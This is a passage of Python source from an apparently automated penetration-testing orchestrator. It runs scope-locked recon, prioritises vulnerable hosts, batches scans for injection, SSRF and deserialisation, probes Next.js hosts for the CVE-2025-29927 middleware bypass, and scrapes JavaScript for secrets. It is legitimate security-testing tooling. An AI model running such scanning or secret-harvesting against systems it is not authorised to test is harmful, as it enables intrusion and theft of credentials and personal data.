    # P0: persist the EXACT-HOST allowlist so recon.sh/scanner.sh filter every phase through it
    # (fail-closed) under scope-lock. Domain / --targets-file only — IP/CIDR scope is the range itself.
    _allow_env = ""
    if scope_lock and (_target_type == "domain" or targets_file):
        try:
            _scope_dir = os.path.join(recon_dir, "scope")
            os.makedirs(_scope_dir, exist_ok=True)
            _allow_path = os.path.join(_scope_dir, "allow.txt")
            if targets_file:
                _allow_hosts = [ln.strip() for ln in open(targets_file)
                                if ln.strip() and not ln.lstrip().startswith("#")]
            else:
                _allow_hosts = [domain]              # apex only — www is NOT auto-scoped
            with open(_allow_path, "w") as _af:
                _af.write("\n".join(_allow_hosts) + "\n")
            _allow_env = f"SCOPE_ALLOW_FILE={shlex.quote(_allow_path)} "
        except OSError as _e:
            _reason = f"scope allowlist persist failed ({_e}) — recon not started"
            log("err", _reason)
            _mark_degraded("recon", _reason)
            _brain_phase_complete("RECON", False, detail=_reason, artifacts={"recon": recon_dir})
            return False
    ok = run_live(
        f'{adaptive_env}{_scope_env}{_allow_env}{_type_env}{_maxurl_env}{_full_env}{_targets_env}'
        f'RECON_OUT_DIR="{recon_dir}" RECON_SESSION_ID="{active_session_id or ""}" '
        f'BATCH_SIZE={batch_size} bash "{script}" "{domain}" {quick_flag} {resume_flag}',
        timeout=_dynamic_timeout,
        watch_file=recon_dir,
        watch_phase="RECON",
        watch_interval=WATCHDOG_INTERVAL,
        watch_max_stale=WATCHDOG_MAX_IDLE,
    )
    # P1 fail-closed: recon.sh writes live/.probe.failed when httpx was unhealthy
    # or crashed on every batch — the live-host set is a TOOL FAILURE, not a
    # genuine empty result. Never let downstream treat it as authoritative.
    _probe_failed = os.path.join(recon_dir, "live", ".probe.failed")
    if os.path.isfile(_probe_failed):
        try:
            _reason = open(_probe_failed).read().strip() or "httpx probe failed"
        except OSError:
            _reason = "httpx probe failed"
        log("err", f"RECON probe phase FAILED (httpx): {_reason}")
        log("err", "  Live-host set is untrustworthy — treating RECON as failed (re-run/--resume to re-probe).")
        _mark_degraded("recon", f"httpx probe failed: {_reason}")
        ok = False
    _brain_phase_complete(
        "RECON",
        ok,
        detail=f"target={domain} batch={batch_size} resume={resume} session={active_session_id or 'legacy'}",
        artifacts={"recon": recon_dir},
    )
    if ok:
        state = _update_target_state_from_artifacts(domain, session_id=active_session_id)
        propagated = _propagate_exposed_paths(domain, session_id=active_session_id)
        if propagated:
            log("warn", f"Cross-subdomain propagation surfaced {propagated} additional exposure hit(s)")
        _scan_exposed_data_pii(domain, session_id=active_session_id)  # v10.6.0 — look INSIDE exposed dirs
        git_promoted = _promote_git_exposure_findings(domain, session_id=active_session_id)
        if git_promoted:
            log("warn", f"Promoted {git_promoted} .git exposure host(s) → findings/exposure/git_exposure.txt")
        if not propagated and state.get("waf_hosts"):
            log("info", f"Persistent state: {len(state.get('waf_hosts', []))} WAF-heavy host(s) remembered")
    return ok


def run_prioritize(domain: str) -> bool:
    log("info", f"Tech-CVE prioritization: {domain}")
    recon_dir   = _resolve_recon_dir(domain)
    httpx_file  = os.path.join(recon_dir, "live", "httpx_full.txt")
    output_file = os.path.join(recon_dir, "priority", "prioritized_hosts.txt")
    if not os.path.isfile(httpx_file):
        log("err", f"No httpx data at {httpx_file} — run recon first")
        return False
    scorer = os.path.join(SCRIPT_DIR, "prioritize.py")
    priority_dir = os.path.join(recon_dir, "priority")
    os.makedirs(priority_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("PRIORITIZE", f"target={domain}")
    ok, output = run_cmd(
        f'python3 "{scorer}" "{httpx_file}" "{output_file}"',
        timeout=120,
        watch_file=priority_dir,
        watch_phase="PRIORITIZE",
    )
    print(output)
    if ok:
        priority_json = os.path.splitext(output_file)[0] + ".json"
        buckets = _load_json(priority_json, {})
        if isinstance(buckets, dict):
            for severity in ("critical", "high", "medium", "low"):
                hosts = [
                    item.get("url", "").strip()
                    for item in buckets.get(severity, [])
                    if isinstance(item, dict) and item.get("url")
                ]
                bucket_file = os.path.join(priority_dir, f"{severity}_hosts.txt")
                with open(bucket_file, "w") as fh:
                    fh.write("\n".join(hosts) + ("\n" if hosts else ""))
        _log_best_validation_targets(recon_dir, limit=10)
    _brain_phase_complete(
        "PRIORITIZE",
        ok,
        detail=f"target={domain}",
        artifacts={"priority": priority_dir, "httpx": httpx_file},
    )
    return ok


def run_vuln_scan(
    domain: str,
    quick: bool = False,
    skip_items: set[str] | None = None,
    full: bool = False,
    allow_destructive: bool = False,
) -> bool:
    skip_items = skip_items or set()
    recon_dir = _resolve_recon_dir(domain)
    if not os.path.isdir(recon_dir):
        log("err", f"No recon data for {domain}. Run recon first.")
        return False
    priority_file = os.path.join(recon_dir, "priority", "prioritized_hosts.txt")
    if _file_nonempty(os.path.join(recon_dir, "live", "httpx_full.txt")):
        log("info", "Refreshing tech-CVE prioritization from latest recon artifacts")
        run_prioritize(domain)
    elif not os.path.isfile(priority_file):
        log("info", "Priority files missing — running tech-CVE prioritization first")
        run_prioritize(domain)
    log("phase", f"VULN SCAN: {domain}")
    if _brain and _brain.enabled:
        _brain.phase_start("VULN SCAN", f"target={domain}")
    script     = os.path.join(SCRIPT_DIR, "scanner.sh")
    quick_flag = "--quick" if quick else ""
    full_flag  = "--full" if full else ""
    scan_skip_aliases = {
        "jwt_audit": "jwt",
        "redirect": "redirects",
        "cms_exploit": "cms",
        "cve_hunt": "cves",
        "auth": "auth_bypass",
        "takeovers": "takeover",
        "deserialization": "deserialize",
        "supply_chain": "supplychain",
    }
    skip_values = sorted({
        scan_skip_aliases.get(item, item) for item in skip_items
        if item in {
            "upload", "xss", "sqli", "lfi", "ssti", "ssrf", "cves", "cors", "takeover",
            "misconfig", "jwt", "graphql", "smuggling", "redirects", "idor",
            "auth_bypass", "host_header", "exposure", "cloud", "cms", "sqlmap",
            "jwt_audit", "redirect", "cms_exploit", "cve_hunt", "auth", "takeovers",
            "mfa", "saml", "import", "deserialize", "deserialization", "supplychain",
            "supply_chain",
        }
    })
    skip_flag = f'--skip "{",".join(skip_values)}"' if skip_values else ""
    findings_dir = _resolve_findings_dir(domain, create=True)
    adaptive_env = _shell_env_prefix(_adaptive_runtime_overrides(domain))
    state_change_env = "VAPT_ALLOW_STATE_CHANGES=1 " if allow_destructive else "VAPT_ALLOW_STATE_CHANGES=0 "
    # Batching logic for large targets (e.g. gov.in with 800+ hosts)
    # This prevents the global 1-hour watchdog from killing a huge scan that is actually making progress.
    all_hosts = []
    if os.path.isfile(priority_file):
        all_hosts = [l.strip() for l in open(priority_file) if l.strip()]
    
    if len(all_hosts) > 50:
        # Batch of 50 WAF-fronted hosts couldn't finish scanner.sh's full check suite in
        # one SCAN_TIMEOUT window (real run: Batch 2 SIGKILL'd → INCONCLUSIVE). Smaller
        # batches + the raised SCAN_TIMEOUT let each batch complete.
        batch_size = 25
        log("info", f"Large target list ({len(all_hosts)} hosts) — splitting into batches of {batch_size} for stability")
        batches = [all_hosts[i:i + batch_size] for i in range(0, len(all_hosts), batch_size)]
        
        ok = True
        for i, batch in enumerate(batches):
            batch_num = i + 1
            log("info", f"VULN SCAN: Processing batch {batch_num}/{len(batches)} ({len(batch)} hosts)")
            
            # Create a temporary priority file for this batch
            batch_priority = os.path.join(recon_dir, "priority", f"prioritized_hosts_batch_{batch_num}.txt")
            with open(batch_priority, "w") as fh:
                fh.write("\n".join(batch) + "\n")
            
            # Point the scanner to the batch file via environment override if needed, 
            # but scanner.sh usually reads $RECON_DIR/priority/prioritized_hosts.txt.
            # We temporarily swap it.
            original_priority = priority_file
            backup_priority = priority_file + ".bak"
            if os.path.exists(original_priority):
                shutil.copy2(original_priority, backup_priority)
            
            shutil.copy2(batch_priority, original_priority)
            
            try:
                batch_ok = run_live(
                    f'{adaptive_env}{state_change_env}FINDINGS_OUT_DIR="{findings_dir}" bash "{script}" "{recon_dir}" {quick_flag} {full_flag} {skip_flag}',
                    timeout=SCAN_TIMEOUT,
                    watch_file=findings_dir,
                    watch_phase=f"VULN SCAN (Batch {batch_num}/{len(batches)})",
                    watch_interval=WATCHDOG_INTERVAL,
                    watch_max_stale=WATCHDOG_MAX_IDLE,
                )
                ok = ok and batch_ok
            finally:
                # Restore original
                if os.path.exists(backup_priority):
                    shutil.move(backup_priority, original_priority)
            
            # Break if we hit a critical failure or user interrupt (handled by run_live)
            if not ok and batch_num < len(batches):
                log("warn", f"Batch {batch_num} failed or interrupted — continuing to next batch")
    else:
        ok = run_live(
            f'{adaptive_env}{state_change_env}FINDINGS_OUT_DIR="{findings_dir}" bash "{script}" "{recon_dir}" {quick_flag} {full_flag} {skip_flag}',
            timeout=SCAN_TIMEOUT,
            watch_file=findings_dir,
            watch_phase="VULN SCAN",
            watch_interval=WATCHDOG_INTERVAL,
            watch_max_stale=WATCHDOG_MAX_IDLE,
        )
    _brain_phase_complete(
        "VULN SCAN",
        ok,
        detail=f"target={domain} quick={quick} full={full} skip={','.join(skip_values) or 'none'}",
        artifacts={"findings": findings_dir, "upload": os.path.join(findings_dir, "upload")},
    )
    if ok:
        _update_target_state_from_artifacts(domain, session_id=_runtime_session_id(domain) or _active_recon_session_id(domain))
        propagated = _propagate_exposed_paths(domain, session_id=_runtime_session_id(domain) or _active_recon_session_id(domain))
        if propagated:
            log("warn", f"Cross-subdomain propagation surfaced {propagated} additional exposure hit(s)")
        _scan_exposed_data_pii(domain, session_id=_runtime_session_id(domain) or _active_recon_session_id(domain))  # v10.6.0
        git_promoted = _promote_git_exposure_findings(
            domain, session_id=_runtime_session_id(domain) or _active_recon_session_id(domain))
        if git_promoted:
            log("warn", f"Promoted {git_promoted} .git exposure host(s) → findings/exposure/git_exposure.txt")
    return ok


# ── Next.js CVE-2025-29927 middleware bypass (v9.x) ────────────────────────────
# Added after the published advisory and the 2026-04 engagements where
# several Next.js admin panels were silently bypassable via the
# X-Middleware-Subrequest header. Implementation lives in
# whitebox/nextjs_bypass.py; this wrapper just identifies Next.js hosts
# from httpx output and dispatches the probe.
def run_nextjs_bypass(domain: str) -> bool:
    """Phase: Next.js middleware bypass (CVE-2025-29927).

    Reads ``live/httpx_full.txt`` for hosts fingerprinted as Next.js
    (``X-Powered-By: Next.js`` header or ``/_next/`` path artefacts) and
    runs the differential probe in ``whitebox.nextjs_bypass``.
    """
    log("phase", f"NEXTJS BYPASS: {domain}")
    recon_dir = _resolve_recon_dir(domain)
    httpx_file = os.path.join(recon_dir, "live", "httpx_full.txt")
    if not _file_nonempty(httpx_file):
        log("warn", "No httpx_full.txt — run recon first")
        _brain_phase_complete("NEXTJS BYPASS", False,
                              detail=f"target={domain} missing httpx_full.txt")
        return False

    if _brain and _brain.enabled:
        _brain.phase_start("NEXTJS BYPASS", f"target={domain}")

    # Build the candidate host list from httpx output. httpx writes one
    # line per live host with tech/header annotations — we look for
    # "Next.js" or any "/_next/" reference in the line.
    candidates: list[str] = []
    seen: set[str] = set()
    try:
        with open(httpx_file, "r", errors="ignore") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                low = line.lower()
                if "next.js" not in low and "/_next/" not in low:
                    continue
                # The first whitespace-separated token is the URL.
                url = line.split()[0]
                if url in seen:
                    continue
                seen.add(url)
                candidates.append(url)
    except OSError as e:
        log("err", f"Could not read httpx_full.txt: {e}")
        _brain_phase_complete("NEXTJS BYPASS", False,
                              detail=f"target={domain} httpx read error")
        return False

    if not candidates:
        log("info", "No Next.js hosts detected — skipping CVE-2025-29927 probe")
        _brain_phase_complete("NEXTJS BYPASS", True,
                              detail=f"target={domain} no_nextjs_hosts")
        return True

    log("info", f"  {len(candidates)} Next.js host(s) — probing CVE-2025-29927")
    findings_dir = _resolve_findings_dir(domain, create=True)

    try:
        from whitebox.nextjs_bypass import run as _run_nextjs_bypass
    except Exception as e:
        log("err", f"  whitebox.nextjs_bypass import failed: {e}")
        _brain_phase_complete("NEXTJS BYPASS", False,
                              detail=f"target={domain} import_error")
        return False

    findings = _run_nextjs_bypass(candidates, findings_dir)
    if findings:
        log("crit", f"  {len(findings)} CVE-2025-29927 bypass(es) confirmed")
    else:
        log("ok", "  No middleware bypass detected")

    _brain_phase_complete(
        "NEXTJS BYPASS",
        True,
        detail=f"target={domain} hosts={len(candidates)} findings={len(findings)}",
        artifacts={"nextjs_bypass": os.path.join(findings_dir, "nextjs_bypass")},
    )
    return True


def _count_json_findings(path):
    """Count only valid JSON-object lines. jsluice/trufflehog emit one JSON
    object per finding; tool error lines (e.g. 'unknown flag') and blanks are
    skipped instead of being miscounted as findings."""
    n = 0
    try:
        with open(path, errors="ignore") as fh:
            for ln in fh:
                ln = ln.strip()
                if not ln.startswith("{"):
                    continue
                try:
                    json.loads(ln)
                    n += 1
                except Exception:
                    pass
    except OSError:
        pass
    return n


_JS_MANAGED_NAME_RE = re.compile(r"(?:[0-9a-f]{32}|[0-9a-f]{64})\.js\Z")
_JS_MANIFEST_HEADER = "file\turl\treturncode\ttimed_out\tbytes\tsha256"
_CURL_TRANSIENT_CODES = {5, 6, 7, 18, 28, 35, 47, 52, 55, 56, 92}
_SECRETFINDER_STATUS_FILE = "secretfinder.status.json"


def _sha256_file(path: str) -> str:
    digest = hashlib.sha256()
    with open(path, "rb") as handle:
        for chunk in iter(lambda: handle.read(1024 * 1024), b""):
            digest.update(chunk)
    return digest.hexdigest()


def _atomic_write_text(path: str, content: str) -> None:
    """Publish a managed text artifact atomically, without shell redirection."""
    temporary = f"{path}.tmp.{os.getpid()}.{threading.get_ident()}"
    try:
        with open(temporary, "w", encoding="utf-8") as handle:
            handle.write(content)
        os.replace(temporary, path)
    finally:
        try:
            os.unlink(temporary)
        except OSError:
            pass


def _quarantine_managed_file(path: str, quarantine_dir: str) -> str | None:
    """Move a known managed artifact aside; never sweep unrelated files."""
    if not os.path.lexists(path):
        return None
    os.makedirs(quarantine_dir, exist_ok=True)
    destination = os.path.join(quarantine_dir, os.path.basename(path))
    if os.path.lexists(destination):
        destination += f".{time.time_ns()}"
    try:
        os.replace(path, destination)
    except OSError:
        return None
    return destination


def _manifest_managed_names(manifest: str) -> set[str]:
    """Read only generated bundle names from a current or legacy manifest."""
    names: set[str] = set()
    try:
        with open(manifest, encoding="utf-8", errors="replace") as handle:
            for raw in handle:
                name = raw.rstrip("\n").split("\t", 1)[0]
                if _JS_MANAGED_NAME_RE.fullmatch(name):
                    names.add(name)
    except OSError:
        pass
    return names


def _curl_http_status(result: dict) -> int:
    stdout = str(result.get("stdout") or "").strip()
    if stdout.isdigit() and len(stdout) == 3:
        return int(stdout)
    combined = stdout + "\n" + str(result.get("stderr") or "")
    matches = re.findall(r"(?<!\d)([1-5]\d\d)(?!\d)", combined)
    return int(matches[-1]) if matches else 0


def _curl_failure_is_transient(result: dict, status: int, *, empty: bool) -> bool:
    if result.get("timed_out") or empty:
        return True
    if status in {408, 425, 429} or 500 <= status <= 599:
        return True
    try:
        return int(result.get("returncode", -1)) in _CURL_TRANSIENT_CODES
    except (TypeError, ValueError):
        return False


def _safe_capture(spec: list[str], *, timeout: int, merge_stderr: bool = False) -> dict:
    """Use the fork-safe runner while normalizing spawn failures for callers."""
    try:
        return run_capture(
            spec,
            shell=False,
            merge_stderr=merge_stderr,
            timeout=timeout,
        )
    except Exception as exc:
        return {
            "stdout": "",
            "stderr": f"{type(exc).__name__}: {exc}",
            "returncode": -1,
            "timed_out": isinstance(exc, subprocess.TimeoutExpired),
        }


def _download_js_corpus(js_scan_file: str, dl_dir: str) -> tuple[int, int]:
    """Fetch a fresh, manifested JS corpus with bounded transient retries."""
    os.makedirs(dl_dir, exist_ok=True)
    try:
        with open(js_scan_file, errors="ignore") as handle:
            urls = list(dict.fromkeys(line.strip() for line in handle if line.strip()))
    except OSError:
        urls = []

    workers = max(1, min(int(os.environ.get("JS_DOWNLOAD_WORKERS", "16")), 32))
    max_bytes = max(1024, int(os.environ.get("JS_MAX_FILE_BYTES", str(10 * 1024 * 1024))))
    retries = max(0, min(int(os.environ.get("JS_DOWNLOAD_RETRIES", "3")), 5))
    backoff = max(0.0, min(float(os.environ.get("JS_DOWNLOAD_BACKOFF_SECONDS", "1")), 10.0))

    manifest = os.path.join(dl_dir, "manifest.tsv")
    previous_names = _manifest_managed_names(manifest)
    quarantine_dir = os.path.join(dl_dir, "stale", str(time.time_ns()))
    if os.path.isfile(manifest):
        _quarantine_managed_file(manifest, quarantine_dir)

    def fetch(url: str) -> dict:
        name = hashlib.sha256(url.encode("utf-8", "surrogatepass")).hexdigest() + ".js"
        destination = os.path.join(dl_dir, name)
        temporary = destination + f".part.{threading.get_ident()}"
        result: dict = {"returncode": -1, "timed_out": False, "stdout": "", "stderr": ""}
        size = 0
        for attempt in range(retries + 1):
            try:
                os.unlink(temporary)
            except OSError:
                pass
            result = _safe_capture(
                [
                    "curl", "-fskSL", "--connect-timeout", "5", "--max-time", "20",
                    "--max-filesize", str(max_bytes), "--write-out", "%{http_code}",
                    "-o", temporary, url,
                ],
                timeout=25,
            )
            try:
                size = os.path.getsize(temporary) if result.get("returncode") == 0 else 0
            except OSError:
                size = 0
            if result.get("returncode") == 0 and size > 0:
                break
            status = _curl_http_status(result)
            if attempt >= retries or not _curl_failure_is_transient(
                    result, status, empty=result.get("returncode") == 0 and size == 0):
                break
            time.sleep(min(backoff * (2 ** attempt), 10.0))

        content_sha256 = ""
        if result.get("returncode") == 0 and size > 0:
            try:
                content_sha256 = _sha256_file(temporary)
                os.replace(temporary, destination)
            except OSError:
                size = 0
                content_sha256 = ""
        if size == 0:
            try:
                os.unlink(temporary)
            except OSError:
                pass
        return {
            "file": name if size else "",
            "url": url,
            "returncode": result.get("returncode", -1),
            "timed_out": bool(result.get("timed_out")),
            "bytes": size,
            "sha256": content_sha256,
        }

    rows: list[dict] = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        rows.extend(pool.map(fetch, urls))

    manifest_lines = [_JS_MANIFEST_HEADER]
    for row in rows:
        manifest_lines.append(
            f"{row['file']}\t{row['url']}\t{row['returncode']}\t"
            f"{int(row['timed_out'])}\t{row['bytes']}\t{row['sha256']}"
        )
    _atomic_write_text(manifest, "\n".join(manifest_lines) + "\n")

    current_names = {str(row["file"]) for row in rows if row["file"]}
    for stale_name in sorted(previous_names - current_names):
        _quarantine_managed_file(os.path.join(dl_dir, stale_name), quarantine_dir)
    return len(urls), len(current_names)


def _current_js_manifest_files(dl_dir: str) -> list[str]:
    """Return only files whose size and hash match the freshly written manifest."""
    manifest = os.path.join(dl_dir, "manifest.tsv")
    verified: list[str] = []
    seen: set[str] = set()
    try:
        with open(manifest, encoding="utf-8", errors="replace") as handle:
            if handle.readline().rstrip("\n") != _JS_MANIFEST_HEADER:
                return []
            for raw in handle:
                parts = raw.rstrip("\n").split("\t")
                if len(parts) != 6:
                    continue
                name, _url, returncode, timed_out, byte_count, expected_hash = parts
                if (name in seen or not re.fullmatch(r"[0-9a-f]{64}\.js", name)
                        or returncode != "0" or timed_out != "0"
                        or not re.fullmatch(r"[0-9a-f]{64}", expected_hash)):
                    continue
                try:
                    expected_size = int(byte_count)
                except ValueError:
                    continue
                path = os.path.join(dl_dir, name)
                try:
                    if expected_size <= 0 or os.path.getsize(path) != expected_size:
                        continue
                    if _sha256_file(path) != expected_hash:
                        continue
                except OSError:
                    continue
                seen.add(name)
                verified.append(path)
    except OSError:
        return []
    return verified


# ── NEW: JS Analysis ───────────────────────────────────────────────────────────
def _secretfinder_dependency_check() -> tuple[bool, str]:
    """Verify SecretFinder's declared imports in the active Python runtime."""
    completed = _safe_capture(
        [
            sys.executable,
            "-c",
            "import jsbeautifier, lxml, requests, requests_file",
        ],
        timeout=15,
    )
    if completed.get("timed_out"):
        return False, "dependency preflight timed out after 15s"
    detail = str(completed.get("stderr") or completed.get("stdout") or "").strip()
    return completed.get("returncode") == 0, detail[:500]


def _capture_failure_detail(result: dict) -> str:
    if result.get("timed_out"):
        return "timed out"
    detail = str(result.get("stderr") or result.get("stdout") or "").strip()
    return f"rc={result.get('returncode', -1)}" + (f": {detail[:300]}" if detail else "")


def _write_capture_diagnostic(path: str, result: dict, spec: list[str]) -> None:
    content = (
        f"command={shlex.join(spec)}\n"
        f"returncode={result.get('returncode', -1)}\n"
        f"timed_out={bool(result.get('timed_out'))}\n\n"
        f"{result.get('stdout') or ''}{result.get('stderr') or ''}"
    )
    try:
        _atomic_write_text(path, content)
    except OSError:
        pass


def _run_jsluice_files(jsluice: str, mode: str, files: list[str], output: str,
                       *, workers: int, timeout: int) -> tuple[bool, str]:
    """Run jsluice directly over the manifest-proven file list."""
    spec = [jsluice, mode, "-c", str(workers), *files]
    result = _safe_capture(spec, timeout=timeout)
    if result.get("returncode") != 0 or result.get("timed_out"):
        _write_capture_diagnostic(output + ".error.txt", result, spec)
        return False, _capture_failure_detail(result)
    lines = sorted({line for line in str(result.get("stdout") or "").splitlines() if line})
    try:
        _atomic_write_text(output, "\n".join(lines) + ("\n" if lines else ""))
    except OSError as exc:
        return False, f"could not publish output: {exc}"
    return True, ""


def _secretfinder_runtime_error(output: str) -> bool:
    low = output.lower()
    return any(signal_text in low for signal_text in (
        "traceback (most recent call last)",
        "modulenotfounderror",
        "importerror",
        "syntaxerror",
        "command not found",
        "no such file or directory",
    ))


def _run_secretfinder_files(secretfinder: str, files: list[str], output: str,
                            *, workers: int, timeout: int) -> tuple[int, int, str]:
    """Run one direct SecretFinder argv call per proven local file."""
    def scan(path: str) -> tuple[str, list[str], dict, bool]:
        spec = [sys.executable, secretfinder, "-i", path, "-o", "cli"]
        result = _safe_capture(spec, timeout=timeout)
        combined = str(result.get("stdout") or "") + str(result.get("stderr") or "")
        ok = (result.get("returncode") == 0 and not result.get("timed_out")
              and not _secretfinder_runtime_error(combined))
        return path, spec, result, ok

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        results = list(pool.map(scan, files))

    successful = [item for item in results if item[3]]
    failed = [item for item in results if not item[3]]
    if successful:
        combined_output = "".join(str(item[2].get("stdout") or "") for item in successful)
        try:
            _atomic_write_text(output, combined_output)
        except OSError as exc:
            return 0, len(results), f"could not publish output: {exc}"
    if failed:
        diagnostics = []
        for path, spec, result, _ok in failed:
            diagnostics.append(
                f"file={path}\ncommand={shlex.join(spec)}\n"
                f"{_capture_failure_detail(result)}\n"
                f"{result.get('stdout') or ''}{result.get('stderr') or ''}\n"
            )
        try:
            _atomic_write_text(output + ".error.txt", "\n".join(diagnostics))
        except OSError:
            pass
    detail = f"{len(failed)} of {len(results)} file scan(s) failed" if failed else ""
    return len(successful), len(failed), detail


def _set_secretfinder_status(js_dir: str, *, valid: bool, reason: str,
                             manifest: str = "", output: str = "") -> None:
    status = {"valid": bool(valid), "reason": reason}
    if valid:
        status["manifest_sha256"] = _sha256_file(manifest)
        status["output_sha256"] = _sha256_file(output)
    _atomic_write_text(
        os.path.join(js_dir, _SECRETFINDER_STATUS_FILE),
        json.dumps(status, indent=2, sort_keys=True) + "\n",
    )


def _secretfinder_artifact_is_current(js_dir: str) -> bool:
    """Require provenance for manifest-era SecretFinder output; allow legacy sessions."""
    output = os.path.join(js_dir, "secretfinder.txt")
    if not os.path.isfile(output):
        return False
    manifest = os.path.join(js_dir, "downloaded", "manifest.tsv")
    status_path = os.path.join(js_dir, _SECRETFINDER_STATUS_FILE)
    if not os.path.isfile(status_path):
        return not os.path.isfile(manifest)
    try:
        with open(status_path, encoding="utf-8") as handle:
            status = json.load(handle)
        return bool(status.get("valid")) and (
            status.get("manifest_sha256") == _sha256_file(manifest)
            and status.get("output_sha256") == _sha256_file(output)
        )
    except (OSError, ValueError, TypeError):
        return False


def _run_trufflehog_files(trufflehog: str, files: list[str], output: str,
                          *, timeout: int) -> tuple[bool, str]:
    """Scan only manifest-proven paths and preserve the real tool exit status."""
    spec = [
        trufflehog, "filesystem", "--json", "--no-update",
        "--fail-on-scan-errors", *files,
    ]
    result = _safe_capture(spec, timeout=timeout)
    if result.get("returncode") != 0 or result.get("timed_out"):
        _write_capture_diagnostic(output + ".error.txt", result, spec)
        return False, _capture_failure_detail(result)
    try:
        _atomic_write_text(output, str(result.get("stdout") or ""))
    except OSError as exc:
        return False, f"could not publish output: {exc}"
    return True, ""




_JS_SCHEME_RE = re.compile(r"https?://", re.I)


def _js_url_is_rejected(url: str) -> bool:
    """True for non-absolute, concatenated, semicolon, or multi-scheme URLs."""
    if not url or any(ch in url for ch in (";", " ", "\t", "\r", "\n")):
        return True
    schemes = _JS_SCHEME_RE.findall(url)
    if len(schemes) != 1 or not url.lower().startswith(("http://", "https://")):
        return True
    try:
        parsed = urlsplit(url)
    except ValueError:
        return True
    if parsed.scheme.lower() not in ("http", "https") or not parsed.hostname:
        return True
    return False


def _looks_like_js_url(url: str) -> bool:
    path = (urlsplit(url).path or "").lower().rstrip("/")
    return path.endswith(".js")


def select_js_analysis_urls(lines, *, require_js_suffix: bool = False):
    """Filter JS analysis URLs before any alphabetical cap.

    Concatenated junk (``404page.html?404;http://...``, bare ``;``, multiple
    schemes) sorts first and used to fill JS_ANALYSIS_MAX_URLS. Reject those
    before the cap and prefer real ``*.js`` URLs.

    Returns ``(ordered_urls, rejected_count, unique_count)``.
    """
    unique = []
    seen = set()
    for line in lines:
        text = (line or "").strip()
        if not text or text in seen:
            continue
        seen.add(text)
        unique.append(text)
    js_urls = []
    other_urls = []
    rejected = 0
    for url in unique:
        if _js_url_is_rejected(url) or (require_js_suffix and not _looks_like_js_url(url)):
            rejected += 1
            continue
        if _looks_like_js_url(url):
            js_urls.append(url)
        else:
            other_urls.append(url)
    return sorted(js_urls) + sorted(other_urls), rejected, len(unique)


def _js_download_failure_summary(dl_dir: str, requested: int, downloaded: int) -> str:
    """Summarize why JS corpus fetch under-delivered (no fake success).

    Reads the provenance manifest written by `_download_js_corpus`. When every
    fetch fails behind Cloudflare/WAF (403/503/challenge HTML), surface that as
    the degrade reason instead of a bare "0 of N" line.
    """
    base = f"downloaded {downloaded} of {requested} selected JS URLs"
    if requested <= 0:
        return base
    manifest = os.path.join(dl_dir, "manifest.tsv")
    status_counts: dict[str, int] = {}
    timed_out = 0
    empty_ok = 0
    curl_fail = 0
    curl_hist: dict[int, int] = {}
    try:
        with open(manifest, encoding="utf-8", errors="replace") as handle:
            header = handle.readline().rstrip("\n")
            if header != _JS_MANIFEST_HEADER:
                return base + "; manifest unreadable — check network/WAF"
            for raw in handle:
                parts = raw.rstrip("\n").split("\t")
                if len(parts) < 5:
                    continue
                _name, _url, returncode, timed_flag, byte_count = parts[:5]
                if timed_flag == "1":
                    timed_out += 1
                try:
                    rc = int(returncode)
                    size = int(byte_count)
                except ValueError:
                    curl_fail += 1
                    continue
                if rc == 0 and size == 0:
                    empty_ok += 1
                elif rc != 0:
                    curl_hist[rc] = curl_hist.get(rc, 0) + 1
                    # curl -w %{http_code} lands in stdout; we only stored rc.
                    # Map common curl exit codes to human reasons.
                    if rc == 22:  # HTTP error (403/404/5xx with -f)
                        status_counts["http_error(curl_22)"] = status_counts.get("http_error(curl_22)", 0) + 1
                    elif rc == 28:
                        status_counts["timeout(curl_28)"] = status_counts.get("timeout(curl_28)", 0) + 1
                    elif rc == 6:
                        status_counts["dns_fail(curl_6)"] = status_counts.get("dns_fail(curl_6)", 0) + 1
                    elif rc == 7:
                        status_counts["connect_fail(curl_7)"] = status_counts.get("connect_fail(curl_7)", 0) + 1
                    elif rc == 35:
                        status_counts["tls_fail(curl_35)"] = status_counts.get("tls_fail(curl_35)", 0) + 1
                    else:
                        status_counts[f"curl_rc_{rc}"] = status_counts.get(f"curl_rc_{rc}", 0) + 1
                    curl_fail += 1
    except OSError:
        return base + "; could not read download manifest"

    bits = [base]
    if curl_hist:
        bits.append(", ".join(f"curl_{rc}={curl_hist[rc]}" for rc in sorted(curl_hist)))
    if timed_out:
        bits.append(f"timed_out={timed_out}")
    if empty_ok:
        bits.append(f"empty_body={empty_ok}")
    if status_counts:
        top = ", ".join(f"{k}={v}" for k, v in sorted(status_counts.items(), key=lambda kv: -kv[1])[:6])
        bits.append(f"failures: {top}")
    # Heuristic: curl exit 22 on most URLs → likely WAF/Cloudflare challenge or 403.
    http_err = status_counts.get("http_error(curl_22)", 0)
    if downloaded == 0 and http_err >= max(1, requested // 2):
        bits.append(
            "likely Cloudflare/WAF or HTTP block on JS hosts "
            "(not a local tool bug; raise JS_DOWNLOAD_RETRIES or fetch via authenticated session)"
        )
    elif downloaded == 0 and timed_out >= max(1, requested // 2):
        bits.append("majority timed out — target slow or dropping connections")
    elif downloaded == 0:
        bits.append("no fresh corpus to analyze")
    return "; ".join(bits)


def run_js_analysis(domain: str) -> bool:
    """
    Phase: JS Analysis
    1. Collect JS URLs from katana output / urls.txt
    2. jsluice  → extract endpoints, secrets, URLs from each JS file
    3. SecretFinder → regex-based secret extraction
    4. trufflehog → entropy-based secrets from crawled JS
    """
    log("phase", f"JS ANALYSIS: {domain}")
    recon_dir = _resolve_recon_dir(domain)
    js_dir    = os.path.join(recon_dir, "js")
    os.makedirs(js_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("JS ANALYSIS", f"target={domain}")

    jsluice_out = os.path.join(js_dir, "jsluice_secrets.txt")
    endpoints_out = os.path.join(js_dir, "jsluice_endpoints.txt")
    sf_out = os.path.join(js_dir, "secretfinder.txt")
    sf_status = os.path.join(js_dir, _SECRETFINDER_STATUS_FILE)
    tf_out = os.path.join(js_dir, "trufflehog.json")
    output_quarantine = os.path.join(js_dir, "stale-evidence", str(time.time_ns()))
    for managed_output in (jsluice_out, endpoints_out, sf_out, sf_status, tf_out):
        _quarantine_managed_file(managed_output, output_quarantine)
    try:
        _set_secretfinder_status(js_dir, valid=False, reason="JS analysis has no current output")
    except OSError as exc:
